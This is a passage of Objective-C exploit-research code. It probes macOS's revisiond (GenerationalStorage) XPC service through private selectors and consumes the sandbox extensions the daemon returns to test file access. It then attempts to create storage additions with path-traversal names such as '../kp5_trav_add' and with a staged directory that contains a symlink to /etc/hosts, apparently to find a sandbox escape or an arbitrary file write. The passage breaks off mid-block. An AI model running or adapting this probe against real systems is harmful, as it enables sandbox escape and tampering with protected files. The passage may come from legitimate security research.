                        SEL stgDocSel = NSSelectorFromString(@"stagingPrefixForDocumentID:");
                        if (mgr2 && [mgr2 respondsToSelector:stgDocSel]) {
                            id docIdArg = nil;
                            @try { docIdArg = [xpcStore valueForKey:@"documentID"]; } @catch (NSException *e) { (void)e; }
                            id spMgr = ((id (*)(id, SEL, id))[mgr2 methodForSelector:stgDocSel])(mgr2, stgDocSel, docIdArg);
                            [report appendFormat:@"  GSStorageManager stagingPrefix(docID=%@): %@\n", docIdArg ?: @"nil", spMgr ?: @"nil"];
                        }
                    }
                }
                NSFileHandle *fh = [NSFileHandle fileHandleForReadingAtPath:xpcProbePath];
                struct stat fhSt = {0};
                int fhStatRc = fh ? fstat(fh.fileDescriptor, &fhSt) : -1;
                if (opt.unsignedIntegerValue == 0) {
                    [report appendFormat:@"  NSXPC GSProtocol fh=%d wrote=%d wErr=%@ store=%d docid=%llu dev=0x%x ino=%llu\n",
                     fh != nil, (int)xpcWrote, xpcWriteErr ? xpcWriteErr.localizedDescription : @"none",
                     xpcStore != nil, xpcDocId, (unsigned)fhSt.st_dev, (unsigned long long)fhSt.st_ino];
                }
                if (fh) {
                    NSMutableSet *replyClasses = [NSMutableSet setWithObjects:[NSString class], [NSData class], [NSNumber class], [NSDictionary class], [NSArray class], [NSError class], [NSURL class], [NSUUID class], nil];
                    if (docIdClsDbg) [replyClasses addObject:docIdClsDbg];

                    NSString *(^repSigDesc)(SEL) = ^NSString *(SEL targetSel) {
                        SEL repSigSel = NSSelectorFromString(@"replyBlockSignatureForSelector:");
                        if (![iface respondsToSelector:repSigSel]) return @"?";
                        Method m = class_getInstanceMethod([iface class], repSigSel);
                        char retType[16] = {0};
                        if (m) method_getReturnType(m, retType, sizeof(retType));
                        @try {
                            if (retType[0] == '@') {
                                id (*fn)(id, SEL, SEL) = (id (*)(id, SEL, SEL))[iface methodForSelector:repSigSel];
                                id val = fn ? fn(iface, repSigSel, targetSel) : nil;
                                return val ? [val description] : @"nil";
                            }
                            if (retType[0] == '*') {
                                const char *(*fn)(id, SEL, SEL) = (const char *(*)(id, SEL, SEL))[iface methodForSelector:repSigSel];
                                const char *cval = fn ? fn(iface, repSigSel, targetSel) : NULL;
                                return cval ? [NSString stringWithUTF8String:cval] : @"nil";
                            }
                        } @catch (NSException *ex) {
                            return [NSString stringWithFormat:@"none(%@)", ex.name ?: @"EXC"];
                        }
                        return [NSString stringWithFormat:@"ret=%s", retType[0] ? retType : "?"];
                    };

                    SEL supH = NSSelectorFromString(@"isPermanentStorageSupportedForHandle:reply:");
                    if (protocol_getMethodDescription(gsProto, supH, YES, YES).name != NULL) {
                        __block NSString *supRes = @"WAIT";
                        dispatch_semaphore_t hSem = dispatch_semaphore_create(0);
                        id p1 = [nx remoteObjectProxyWithErrorHandler:^(NSError *err) {
                            supRes = [NSString stringWithFormat:@"XPCERR(%@:%ld)", err.domain, (long)err.code];
                            dispatch_semaphore_signal(hSem);
                        }];
                        void (^blk)(BOOL, NSError *) = ^(BOOL ok, NSError *e) {
                            supRes = [NSString stringWithFormat:@"ok=%d err=%@", (int)ok, e ? e.localizedDescription : @"none"];
                            dispatch_semaphore_signal(hSem);
                        };
                        ((void (*)(id, SEL, NSFileHandle *, void (^)(BOOL, NSError *)))objc_msgSend)(p1, supH, fh, blk);
                        dispatch_semaphore_wait(hSem, dispatch_time(DISPATCH_TIME_NOW, 1000 * NSEC_PER_MSEC));
                        [report appendFormat:@"  NSXPC(opt=%lu) isPermSup(fh): %@\n", (unsigned long)opt.unsignedIntegerValue, supRes];
                    }
                    SEL idH = NSSelectorFromString(@"permanentStorageIDForHandle:reply:");
                    if (protocol_getMethodDescription(gsProto, idH, YES, YES).name != NULL) {
                        NSString *rsig = repSigDesc(idH);
                        __block NSString *idRes = @"WAIT";
                        dispatch_semaphore_t hSem = dispatch_semaphore_create(0);
                        id p2 = [nx remoteObjectProxyWithErrorHandler:^(NSError *err) {
                            idRes = [NSString stringWithFormat:@"XPCERR(%@:%ld:%@)", err.domain, (long)err.code, err.localizedDescription];
                            dispatch_semaphore_signal(hSem);
                        }];
                        void (^blk)(uint64_t, NSError *) = ^(uint64_t permId, NSError *e) {
                            idRes = [NSString stringWithFormat:@"id=%llu err=%@", permId, e ? e.localizedDescription : @"none"];
                            dispatch_semaphore_signal(hSem);
                        };
                        ((void (*)(id, SEL, NSFileHandle *, void (^)(uint64_t, NSError *)))objc_msgSend)(p2, idH, fh, blk);
                        dispatch_semaphore_wait(hSem, dispatch_time(DISPATCH_TIME_NOW, 1000 * NSEC_PER_MSEC));
                        [report appendFormat:@"  NSXPC(opt=%lu) permID(fh)[sig=%@]: %@ (nx=%@)\n",
                         (unsigned long)opt.unsignedIntegerValue, rsig, idRes, nxStatus];
                    }
                    SEL pfxH = NSSelectorFromString(@"permanentStoragePrefixForHandle:reply:");
                    if (protocol_getMethodDescription(gsProto, pfxH, YES, YES).name != NULL) {
                        @try { [iface setClasses:replyClasses forSelector:pfxH argumentIndex:0 ofReply:YES]; } @catch (NSException *ex) { (void)ex; }
                        __block NSString *pfxRes = @"WAIT";
                        dispatch_semaphore_t hSem = dispatch_semaphore_create(0);
                        id p3 = [nx remoteObjectProxyWithErrorHandler:^(NSError *err) {
                            pfxRes = [NSString stringWithFormat:@"XPCERR(%@:%ld)", err.domain, (long)err.code];
                            dispatch_semaphore_signal(hSem);
                        }];
                        void (^blk)(id, NSError *) = ^(id res, NSError *e) {
                            pfxRes = [NSString stringWithFormat:@"res=%@ err=%@", res ?: @"nil", e ? e.localizedDescription : @"none"];
                            dispatch_semaphore_signal(hSem);
                        };
                        ((void (*)(id, SEL, NSFileHandle *, void (^)(id, NSError *)))objc_msgSend)(p3, pfxH, fh, blk);
                        dispatch_semaphore_wait(hSem, dispatch_time(DISPATCH_TIME_NOW, 1000 * NSEC_PER_MSEC));
                        [report appendFormat:@"  NSXPC(opt=%lu) permPrefix(fh): %@\n", (unsigned long)opt.unsignedIntegerValue, pfxRes];
                    }
                    SEL fidSel = NSSelectorFromString(@"getFileIdForDocumentId:onDevice:reply:");
                    if (protocol_getMethodDescription(gsProto, fidSel, YES, YES).name != NULL && fhStatRc == 0) {
                        NSString *fsig = repSigDesc(fidSel);
                        __block NSString *fidRes = @"WAIT";
                        dispatch_semaphore_t hSem = dispatch_semaphore_create(0);
                        id p4 = [nx remoteObjectProxyWithErrorHandler:^(NSError *err) {
                            fidRes = [NSString stringWithFormat:@"XPCERR(%@:%ld:%@)", err.domain, (long)err.code, err.localizedDescription];
                            dispatch_semaphore_signal(hSem);
                        }];
                        void (^blk)(uint64_t, int64_t, int32_t) = ^(uint64_t fileId, int64_t v2, int32_t v3) {
                            fidRes = [NSString stringWithFormat:@"fid=%llu v2=%lld v3=%d", fileId, v2, v3];
                            dispatch_semaphore_signal(hSem);
                        };
                        ((void (*)(id, SEL, uint64_t, int32_t, void (^)(uint64_t, int64_t, int32_t)))objc_msgSend)(p4, fidSel, xpcDocId ?: 1ULL, (int32_t)fhSt.st_dev, blk);
                        dispatch_semaphore_wait(hSem, dispatch_time(DISPATCH_TIME_NOW, 1000 * NSEC_PER_MSEC));
                        [report appendFormat:@"  NSXPC(opt=%lu) getFileId(doc=%llu,dev=0x%x)[sig=%@]: %@ (nx=%@)\n",
                         (unsigned long)opt.unsignedIntegerValue, xpcDocId ?: 1ULL, (unsigned)fhSt.st_dev, fsig, fidRes, nxStatus];
                    }
                    SEL stgPfxSel = NSSelectorFromString(@"stagingPrefixForDevice:volumeUUID:reply:");
                    struct objc_method_description stgMd = protocol_getMethodDescription(gsProto, stgPfxSel, YES, YES);
                    if (stgMd.name == NULL) stgMd = protocol_getMethodDescription(gsProto, stgPfxSel, NO, YES);
                    if (stgMd.name != NULL && fhStatRc == 0) {
                        NSString *ssig = repSigDesc(stgPfxSel);
                        uint8_t ubytes[16] = {0};
                        NSString *volUuidStr = nil;
                        [xpcURL getResourceValue:&volUuidStr forKey:NSURLVolumeUUIDStringKey error:nil];
                        NSUUID *volUuid = volUuidStr ? [[NSUUID alloc] initWithUUIDString:volUuidStr] : nil;
                        if (volUuid) [volUuid getUUIDBytes:ubytes];
                        NSData *uData = [NSData dataWithBytes:ubytes length:16];

                        if (opt.unsignedIntegerValue == 0) {
                            typedef id (*KPGSIfaceFn)(void);
                            KPGSIfaceFn gsIfaceFn = (KPGSIfaceFn)dlsym(RTLD_DEFAULT, "GSDaemonInterface");
                            id realIface = gsIfaceFn ? gsIfaceFn() : nil;
                            SEL clsForSel = NSSelectorFromString(@"classesForSelector:argumentIndex:ofReply:");
                            NSString *(^clsDesc)(id, SEL, NSUInteger, BOOL) = ^NSString *(id tgtIf, SEL s, NSUInteger idx, BOOL rep) {
                                if (!tgtIf || ![tgtIf respondsToSelector:clsForSel]) return @"none";
                                NSSet *cs = ((NSSet *(*)(id, SEL, SEL, NSUInteger, BOOL))[tgtIf methodForSelector:clsForSel])(tgtIf, clsForSel, s, idx, rep);
                                if (!cs.count) return @"[]";
                                NSMutableArray *names = [NSMutableArray array];
                                for (Class c in cs) [names addObject:NSStringFromClass(c)];
                                [names sortUsingSelector:@selector(compare:)];
                                return [NSString stringWithFormat:@"[%@]", [names componentsJoinedByString:@","]];
                            };
                            SEL openStorSelDbg = NSSelectorFromString(@"permanentStorageOpenForHandle:withRemoteID:andDocumentID:reply:");
                            [report appendFormat:@"  GS GSDaemonInterface=%p stgArg1=%@ stgRep0=%@ stgRep1=%@ openArg0=%@ openArg2=%@ openRep0=%@\n",
                             realIface,
                             clsDesc(realIface ?: iface, stgPfxSel, 1, NO),
                             clsDesc(realIface ?: iface, stgPfxSel, 0, YES),
                             clsDesc(realIface ?: iface, stgPfxSel, 1, YES),
                             clsDesc(realIface ?: iface, openStorSelDbg, 0, NO),
                             clsDesc(realIface ?: iface, openStorSelDbg, 2, NO),
                             clsDesc(realIface ?: iface, openStorSelDbg, 0, YES)];

                            // Isolated opt=0 NSXPC probe for stagingPrefix (NSUUID vs NSData) using real GSDaemonInterface if available
                            for (NSString *mode in @[@"NSUUID", @"NSData"]) {
                                id nxIso = [(id)[nxCls alloc] initWithMachServiceName:@"com.apple.revisiond" options:0];
                                id isoIface = realIface ?: [ifaceCls interfaceWithProtocol:gsProto];
                                if (!realIface) {
                                    @try {
                                        [isoIface setClasses:replyClasses forSelector:stgPfxSel argumentIndex:0 ofReply:YES];
                                        [isoIface setClasses:replyClasses forSelector:stgPfxSel argumentIndex:1 ofReply:YES];
                                    } @catch (NSException *ex) { (void)ex; }
                                }
                                [nxIso setRemoteObjectInterface:isoIface];
                                __block NSString *isoSt = @"LIVE";
                                __block NSString *isoRes = @"WAIT";
                                dispatch_semaphore_t iSem = dispatch_semaphore_create(0);
                                [nxIso setInterruptionHandler:^{ isoSt = @"INTERRUPTED"; dispatch_semaphore_signal(iSem); }];
                                [nxIso setInvalidationHandler:^{ isoSt = @"INVALIDATED"; dispatch_semaphore_signal(iSem); }];
                                [nxIso resume];
                                id pIso = [nxIso remoteObjectProxyWithErrorHandler:^(NSError *err) {
                                    isoRes = [NSString stringWithFormat:@"XPCERR(%@:%ld:%@)", err.domain, (long)err.code, err.localizedDescription];
                                    dispatch_semaphore_signal(iSem);
                                }];
                                id argObj = [mode isEqualToString:@"NSUUID"] ? (id)volUuid : (id)uData;
                                void (^blk)(NSString *, NSData *, NSError *) = ^(NSString *pfx, NSData *extData, NSError *e) {
                                    int preAcc = pfx ? access(pfx.fileSystemRepresentation, R_OK | W_OK) : -1;
                                    int64_t sbH = -1;
                                    int postAcc = preAcc;
                                    if (extData.length > 0 && pfx) {
                                        const char *eb = (const char *)extData.bytes;
                                        if (eb[extData.length - 1] == '\0') {
                                            typedef int64_t (*KPSbConsume2)(const char *);
                                            typedef int (*KPSbRelease2)(int64_t);
                                            KPSbConsume2 sc2 = (KPSbConsume2)dlsym(RTLD_DEFAULT, "sandbox_extension_consume");
                                            KPSbRelease2 sr2 = (KPSbRelease2)dlsym(RTLD_DEFAULT, "sandbox_extension_release");
                                            if (sc2) sbH = sc2(eb);
                                            postAcc = access(pfx.fileSystemRepresentation, R_OK | W_OK);
                                            if (sbH >= 0 && sr2) sr2(sbH);
                                        }
                                    }
                                    isoRes = [NSString stringWithFormat:@"pfx=%@ extLen=%lu h=%lld rw=(%d->%d) err=%@",
                                              pfx ?: @"nil", (unsigned long)extData.length, sbH, preAcc, postAcc,
                                              e ? e.localizedDescription : @"none"];
                                    dispatch_semaphore_signal(iSem);
                                };
                                ((void (*)(id, SEL, int32_t, id, void (^)(NSString *, NSData *, NSError *)))objc_msgSend)(
                                    pIso, stgPfxSel, (int32_t)fhSt.st_dev, argObj ?: uData, blk);
                                dispatch_semaphore_wait(iSem, dispatch_time(DISPATCH_TIME_NOW, 1000 * NSEC_PER_MSEC));
                                [nxIso invalidate];
                                [report appendFormat:@"  NSXPC(iso-opt0) stagingPrefix(%@)[sig=%@]: %@ (nx=%@)\n",
                                 mode, ssig, isoRes, isoSt];
                            }
                        } else {
                            @try {
                                [iface setClasses:replyClasses forSelector:stgPfxSel argumentIndex:0 ofReply:YES];
                                [iface setClasses:replyClasses forSelector:stgPfxSel argumentIndex:1 ofReply:YES];
                            } @catch (NSException *ex) { (void)ex; }
                            __block NSString *spDataRes = @"WAIT";
                            dispatch_semaphore_t hSem = dispatch_semaphore_create(0);
                            id p5 = [nx remoteObjectProxyWithErrorHandler:^(NSError *err) {
                                spDataRes = [NSString stringWithFormat:@"XPCERR(%@:%ld:%@)", err.domain, (long)err.code, err.localizedDescription];
                                dispatch_semaphore_signal(hSem);
                            }];
                            void (^blk)(NSString *, NSData *, NSError *) = ^(NSString *pfx, NSData *extData, NSError *e) {
                                spDataRes = [NSString stringWithFormat:@"pfx=%@ extLen=%lu err=%@",
                                             pfx ?: @"nil", (unsigned long)extData.length, e ? e.localizedDescription : @"none"];
                                dispatch_semaphore_signal(hSem);
                            };
                            ((void (*)(id, SEL, int32_t, id, void (^)(NSString *, NSData *, NSError *)))objc_msgSend)(
                                p5, stgPfxSel, (int32_t)fhSt.st_dev, volUuid ?: (id)uData, blk);
                            dispatch_semaphore_wait(hSem, dispatch_time(DISPATCH_TIME_NOW, 1000 * NSEC_PER_MSEC));
                            [report appendFormat:@"  NSXPC(opt=%lu) stagingPrefix(NSUUID)[t=%s,sig=%@]: %@ (nx=%@)\n",
                             (unsigned long)opt.unsignedIntegerValue, stgMd.types ?: "none", ssig, spDataRes, nxStatus];
                        }
                    }
                    if (opt.unsignedIntegerValue == 0) {
                        Class permCls = NSClassFromString(@"GSPermanentStorage");
                        unsigned int pmCnt = 0;
                        Method *pmM = permCls ? class_copyMethodList(permCls, &pmCnt) : NULL;
                        NSMutableArray<NSString *> *pmNames = [NSMutableArray array];
                        if (pmM) {
                            for (unsigned int mi = 0; mi < pmCnt && mi < 24; mi++) {
                                [pmNames addObject:NSStringFromSelector(method_getName(pmM[mi]))];
                            }
                            free(pmM);
                        }
                        unsigned int piCnt = 0;
                        Ivar *piIvs = permCls ? class_copyIvarList(permCls, &piCnt) : NULL;
                        NSMutableArray<NSString *> *piDesc = [NSMutableArray array];
                        if (piIvs) {
                            for (unsigned int ii = 0; ii < piCnt && ii < 16; ii++) {
                                const char *inm = ivar_getName(piIvs[ii]);
                                const char *itp = ivar_getTypeEncoding(piIvs[ii]);
                                [piDesc addObject:[NSString stringWithFormat:@"%s(%s)", inm ?: "?", itp ?: "?"]];
                            }
                            free(piIvs);
                        }
                        uint64_t xpcRemoteId = 0;
                        if (xpcStore) {
                            @try {
                                id rVal = [xpcStore valueForKey:@"remoteID"];
                                if ([rVal respondsToSelector:@selector(unsignedLongLongValue)]) {
                                    xpcRemoteId = [rVal unsignedLongLongValue];
                                }
                            } @catch (NSException *e) { (void)e; }
                        }
                        [report appendFormat:@"  GSPermanentStorage remoteID=%llu methods(%u)=[%@] ivars(%u)=[%@]\n",
                         xpcRemoteId, pmCnt, [pmNames componentsJoinedByString:@","], piCnt, [piDesc componentsJoinedByString:@","]];
                    }
                    if (opt.unsignedIntegerValue == 0) {
                        SEL openStorSel = NSSelectorFromString(@"permanentStorageOpenForHandle:withRemoteID:andDocumentID:reply:");
                        if (protocol_getMethodDescription(gsProto, openStorSel, YES, YES).name != NULL && xpcDocId) {
                            id docIdObj = nil;
                            @try { docIdObj = [xpcStore valueForKey:@"documentID"]; } @catch (NSException *e) { (void)e; }
                            typedef id (*KPGSIfaceFn2)(void);
                            KPGSIfaceFn2 gsIfaceFn2 = (KPGSIfaceFn2)dlsym(RTLD_DEFAULT, "GSDaemonInterface");
                            id realIface2 = gsIfaceFn2 ? gsIfaceFn2() : nil;
                            SEL openStorSel = NSSelectorFromString(@"permanentStorageOpenForHandle:withRemoteID:andDocumentID:reply:");
                            SEL listStSel = NSSelectorFromString(@"listAdditionsOfStorage:nameSpace:withOptions:withoutOptions:andEnumerationState:completionHandler:");
                            SEL getAddsSel = NSSelectorFromString(@"getAdditionsInStorage:andNameSpace:named:completionHandler:");
                            SEL crAddSel = NSSelectorFromString(@"createAdditionInStorage:stagedFileDescriptor:creationInfo:completionHandler:");
                            SEL closeStSel = NSSelectorFromString(@"permanentStorageClose:");
                            SEL listPathSel = NSSelectorFromString(@"listAdditionsUnderPath:withNameSpace:withOptions:withoutOptions:andEnumerationState:completionHandler:");
                            SEL hintSel = NSSelectorFromString(@"hintDocIDCreationForFileHandle:");
                            SEL getOneSel = NSSelectorFromString(@"getAdditionInStorage:andNameSpace:named:completionHandler:");
                            SEL setOptSel = NSSelectorFromString(@"setAdditionOptionsInStorage:nameSpace:additionName:value:reply:");
                            SEL mergeInfoSel = NSSelectorFromString(@"mergeAdditionInfoValueInStorage:nameSpace:additionName:value:reply:");
                            SEL remAddsSel = NSSelectorFromString(@"removeAdditionsInStorage:removalInfo:completionHandler:");
                            SEL getFidSel = NSSelectorFromString(@"getFileIdForDocumentId:onDevice:reply:");

                            id openIface = realIface2 ?: [ifaceCls interfaceWithProtocol:gsProto];
                            if (!realIface2) {
                                @try {
                                    NSMutableSet *gsReplyCls = [replyClasses mutableCopy];
                                    Class gsAddCls = NSClassFromString(@"GSAddition");
                                    if (gsAddCls) [gsReplyCls addObject:gsAddCls];
                                    [openIface setClasses:gsReplyCls forSelector:listStSel argumentIndex:0 ofReply:YES];
                                    [openIface setClasses:gsReplyCls forSelector:listStSel argumentIndex:1 ofReply:YES];
                                    [openIface setClasses:gsReplyCls forSelector:getAddsSel argumentIndex:0 ofReply:YES];
                                    [openIface setClasses:gsReplyCls forSelector:getAddsSel argumentIndex:1 ofReply:YES];
                                    [openIface setClasses:gsReplyCls forSelector:crAddSel argumentIndex:2 ofReply:NO];
                                    [openIface setClasses:gsReplyCls forSelector:crAddSel argumentIndex:0 ofReply:YES];
                                    [openIface setClasses:gsReplyCls forSelector:crAddSel argumentIndex:1 ofReply:YES];
                                    [openIface setClasses:gsReplyCls forSelector:crAddSel argumentIndex:2 ofReply:YES];
                                    [openIface setClasses:gsReplyCls forSelector:listPathSel argumentIndex:0 ofReply:YES];
                                    [openIface setClasses:gsReplyCls forSelector:listPathSel argumentIndex:1 ofReply:YES];
                                    [openIface setClasses:gsReplyCls forSelector:getOneSel argumentIndex:0 ofReply:YES];
                                    [openIface setClasses:gsReplyCls forSelector:getOneSel argumentIndex:1 ofReply:YES];
                                    [openIface setClasses:gsReplyCls forSelector:getOneSel argumentIndex:2 ofReply:YES];
                                    [openIface setClasses:gsReplyCls forSelector:mergeInfoSel argumentIndex:3 ofReply:NO];
                                    [openIface setClasses:gsReplyCls forSelector:remAddsSel argumentIndex:1 ofReply:NO];
                                    [openIface setClasses:gsReplyCls forSelector:remAddsSel argumentIndex:0 ofReply:YES];
                                    [openIface setClasses:gsReplyCls forSelector:remAddsSel argumentIndex:1 ofReply:YES];
                                } @catch (NSException *ex) { (void)ex; }
                            }
                            id nxOpen = [(id)[nxCls alloc] initWithMachServiceName:@"com.apple.revisiond" options:0];
                            [nxOpen setRemoteObjectInterface:openIface];
                            __block NSString *openNxSt = @"LIVE";
                            __block NSString *openRes = @"WAIT";
                            dispatch_semaphore_t oSem = dispatch_semaphore_create(0);
                            [nxOpen setInterruptionHandler:^{ openNxSt = @"INTERRUPTED"; dispatch_semaphore_signal(oSem); }];
                            [nxOpen setInvalidationHandler:^{ openNxSt = @"INVALIDATED"; dispatch_semaphore_signal(oSem); }];
                            [nxOpen resume];
                            id pOpen = [nxOpen remoteObjectProxyWithErrorHandler:^(NSError *err) {
                                openRes = [NSString stringWithFormat:@"XPCERR(%@:%ld:%@)", err.domain, (long)err.code, err.localizedDescription];
                                dispatch_semaphore_signal(oSem);
                            }];
                            __block NSNumber *openedStorageNum = nil;
                            __block NSString *openD2Info = @"";
                            __block NSString *openD2Path = nil;
                            __block NSData *openD2ExtData = nil;
                            void (^oBlk)(NSNumber *, NSData *, NSData *, NSError *) = ^(NSNumber *num, NSData *d1, NSData *d2, NSError *e) {
                                openedStorageNum = num;
                                NSString *d1Str = @"";
                                if (d1.length > 0 && ((const char *)d1.bytes)[d1.length - 1] == '\0') {
                                    d1Str = [NSString stringWithFormat:@"('%s')", (const char *)d1.bytes];
                                }
                                if (d2.length > 0 && ((const char *)d2.bytes)[d2.length - 1] == '\0') {
                                    openD2ExtData = [d2 copy];
                                    const char *d2s = (const char *)d2.bytes;
                                    typedef int64_t (*KPSbConsume3)(const char *);
                                    typedef int (*KPSbRelease3)(int64_t);
                                    KPSbConsume3 sc3 = (KPSbConsume3)dlsym(RTLD_DEFAULT, "sandbox_extension_consume");
                                    KPSbRelease3 sr3 = (KPSbRelease3)dlsym(RTLD_DEFAULT, "sandbox_extension_release");
                                    int64_t d2H = -1;
                                    const char *lastSemi = strrchr(d2s, ';');
                                    if (lastSemi) openD2Path = [NSString stringWithUTF8String:lastSemi + 1];
                                    int accPre = lastSemi ? access(lastSemi + 1, R_OK) : -1;
                                    d2H = sc3 ? sc3(d2s) : -1;
                                    int accPost = lastSemi ? access(lastSemi + 1, R_OK) : -1;
                                    int subAccPost = -1;
                                    if (lastSemi) {
                                        NSString *subP = [[NSString stringWithUTF8String:lastSemi + 1] stringByAppendingPathComponent:@"com.apple.documentversions"];
                                        subAccPost = access(subP.fileSystemRepresentation, R_OK);
                                    }
                                    if (d2H >= 0 && sr3) sr3(d2H);
                                    openD2Info = [NSString stringWithFormat:@"(h=%lld,r=%d->%d,sub=%d,'%s')", d2H, accPre, accPost, subAccPost, d2s];
                                }
                                openRes = [NSString stringWithFormat:@"num=%@ d1=%lu%@ d2=%lu%@ err=%@",
                                           num ?: @"nil", (unsigned long)d1.length, d1Str, (unsigned long)d2.length, openD2Info,
                                           e ? e.localizedDescription : @"none"];
                                dispatch_semaphore_signal(oSem);
                            };
                            uint64_t testRemoteId = 1ULL;
                            ((void (*)(id, SEL, NSFileHandle *, uint64_t, id, void (^)(NSNumber *, NSData *, NSData *, NSError *)))objc_msgSend)(
                                pOpen, openStorSel, fh, testRemoteId, docIdObj ?: @(xpcDocId), oBlk);
                            dispatch_semaphore_wait(oSem, dispatch_time(DISPATCH_TIME_NOW, 1000 * NSEC_PER_MSEC));

                            // openIface configured prior to resume above
                            // Run createAdditionInStorage directly on the live open session using staged paths inside stagingPrefix
                            if (openedStorageNum) {
                                int64_t sidCandidates[2] = { (int64_t)testRemoteId, openedStorageNum.longLongValue };
                                // Obtain live stagingPrefix + sandbox extension for st_dev/volUuid on nxOpen
                                __block NSString *liveStgPfx = nil;
                                __block int64_t liveStgSbH = -1;
                                if (stgMd.name != NULL && fhStatRc == 0) {
                                    uint8_t ubytes2[16] = {0};
                                    NSString *vStr2 = nil;
                                    [xpcURL getResourceValue:&vStr2 forKey:NSURLVolumeUUIDStringKey error:nil];
                                    NSUUID *vUuid2 = vStr2 ? [[NSUUID alloc] initWithUUIDString:vStr2] : nil;
                                    if (vUuid2) [vUuid2 getUUIDBytes:ubytes2];
                                    NSData *uData2 = [NSData dataWithBytes:ubytes2 length:16];
                                    dispatch_semaphore_t stgSem = dispatch_semaphore_create(0);
                                    id pStg = [nxOpen remoteObjectProxyWithErrorHandler:^(NSError *err) {
                                        (void)err;
                                        dispatch_semaphore_signal(stgSem);
                                    }];
                                    ((void (*)(id, SEL, int32_t, id, void (^)(NSString *, NSData *, NSError *)))objc_msgSend)(
                                        pStg, stgPfxSel, (int32_t)fhSt.st_dev, vUuid2 ?: (id)uData2, ^(NSString *pfx, NSData *extD, NSError *e) {
                                            (void)e;
                                            if (pfx && extD.length > 0 && ((const char *)extD.bytes)[extD.length - 1] == '\0') {
                                                typedef int64_t (*KPSbConsume4)(const char *);
                                                KPSbConsume4 sc4 = (KPSbConsume4)dlsym(RTLD_DEFAULT, "sandbox_extension_consume");
                                                liveStgSbH = sc4 ? sc4((const char *)extD.bytes) : -1;
                                                liveStgPfx = [pfx copy];
                                            }
                                            dispatch_semaphore_signal(stgSem);
                                        });
                                    dispatch_semaphore_wait(stgSem, dispatch_time(DISPATCH_TIME_NOW, 800 * NSEC_PER_MSEC));
                                }
                                [report appendFormat:@"  NSXPC(same-nx) liveStgPfx=%@ sbH=%lld\n", liveStgPfx ?: @"nil", liveStgSbH];

                                if (protocol_getMethodDescription(gsProto, crAddSel, YES, YES).name != NULL) {
                                    NSString *stgFile = [cacheDir stringByAppendingPathComponent:@"kp5_nsxpc_stage.txt"];
                                    [@"nsxpc_stage_body" writeToFile:stgFile atomically:YES encoding:NSUTF8StringEncoding error:nil];
                                    for (int si = 0; si < 2; si++) {
                                        int64_t candSid = sidCandidates[si];
                                        if (si == 1 && candSid == sidCandidates[0]) continue;
                                        for (NSString *addName in @[@"kp5_direct_add", @"../kp5_trav_add"]) {
                                            NSFileHandle *stgFh = [NSFileHandle fileHandleForReadingAtPath:stgFile];
                                            if (!stgFh) continue;
                                            __block NSString *crRes = @"WAIT";
                                            dispatch_semaphore_t cSem2 = dispatch_semaphore_create(0);
                                            id pCr = [nxOpen remoteObjectProxyWithErrorHandler:^(NSError *err) {
                                                crRes = [NSString stringWithFormat:@"XPCERR(%ld:%@)", (long)err.code, err.localizedDescription];
                                                dispatch_semaphore_signal(cSem2);
                                            }];
                                            NSDictionary *crInfo = @{
                                                @"kGSAdditionName": addName,
                                                @"kGSAdditionNameSpace": @"com.apple.documentversions"
                                            };
                                            void (^crBlk)(NSDictionary *, NSData *, NSData *, NSError *) = ^(NSDictionary *info, NSData *cd1, NSData *cd2, NSError *e) {
                                                crRes = [NSString stringWithFormat:@"info=%lu d1=%lu d2=%lu err=%@",
                                                         (unsigned long)info.count, (unsigned long)cd1.length, (unsigned long)cd2.length,
                                                         e ? e.localizedDescription : @"none"];
                                                dispatch_semaphore_signal(cSem2);
                                            };
                                            ((void (*)(id, SEL, int64_t, NSFileHandle *, NSDictionary *, void (^)(NSDictionary *, NSData *, NSData *, NSError *)))objc_msgSend)(
                                                pCr, crAddSel, candSid, stgFh, crInfo, crBlk);
                                            dispatch_semaphore_wait(cSem2, dispatch_time(DISPATCH_TIME_NOW, 800 * NSEC_PER_MSEC));
                                            [stgFh closeFile];
                                            [report appendFormat:@"  NSXPC(same-nx sid=%lld) createAddition('%@'): %@\n", candSid, addName, crRes];
                                        }
                                    }
                                    [[NSFileManager defaultManager] removeItemAtPath:stgFile error:nil];

                                    // Real staged file + symlinked directory inside liveStgPfx with sid=testRemoteId
                                    if (liveStgPfx) {
                                        [[NSFileManager defaultManager] createDirectoryAtPath:liveStgPfx withIntermediateDirectories:YES attributes:nil error:nil];
                                        NSString *realStgFile = [liveStgPfx stringByAppendingPathComponent:@"kp5_stg_reg.txt"];
                                        NSString *realStgTravFile = [liveStgPfx stringByAppendingPathComponent:@"kp5_stg_trav_src.txt"];
                                        NSError *sfErr = nil;
                                        BOOL sfWrote = [@"staged_inside_rev_prefix" writeToFile:realStgFile atomically:YES encoding:NSUTF8StringEncoding error:&sfErr];
                                        [@"staged_trav_src" writeToFile:realStgTravFile atomically:YES encoding:NSUTF8StringEncoding error:nil];
                                        [report appendFormat:@"  NSXPC(staged) writeFile=%d err=%@\n", (int)sfWrote, sfErr ? sfErr.localizedDescription : @"none"];

                                        NSString *realStgDir = [liveStgPfx stringByAppendingPathComponent:@"kp5_stg_dir"];
                                        [[NSFileManager defaultManager] createDirectoryAtPath:realStgDir withIntermediateDirectories:YES attributes:nil error:nil];
                                        [@"inner_body" writeToFile:[realStgDir stringByAppendingPathComponent:@"inner.txt"] atomically:YES encoding:NSUTF8StringEncoding error:nil];
                                        symlink("/etc/hosts", [realStgDir stringByAppendingPathComponent:@"sym_hosts"].fileSystemRepresentation);

                                        NSString *regAddName = [NSString stringWithFormat:@"kp5_stg_reg_%d", getpid()];
                                        NSString *dirAddName = [NSString stringWithFormat:@"kp5_stg_dir_%d", getpid()];
                                        struct { const char *label; NSString *path; BOOL isDir; NSString *addName; } stgCases[] = {
                                            { "stgReg", realStgFile, NO, regAddName },
                                            { "stgRegTrav", realStgTravFile, NO, @"../kp5_stg_trav" },
                                            { "stgDirSym", realStgDir, YES, dirAddName }
                                        };
                                        for (size_t sci = 0; sci < sizeof(stgCases) / sizeof(stgCases[0]); sci++) {
                                            int sfd = open(stgCases[sci].path.fileSystemRepresentation, O_RDONLY);
                                            if (sfd < 0) {
                                                [report appendFormat:@"  NSXPC(staged %s) open_err=%d\n", stgCases[sci].label, errno];
                                                continue;
                                            }
                                            NSFileHandle *sfh = [[NSFileHandle alloc] initWithFileDescriptor:sfd closeOnDealloc:YES];
                                            __block NSString *scRes = @"WAIT";
                                            __block NSString *createdUrl = nil;
                                            dispatch_semaphore_t scSem = dispatch_semaphore_create(0);
                                            id pSc = [nxOpen remoteObjectProxyWithErrorHandler:^(NSError *err) {
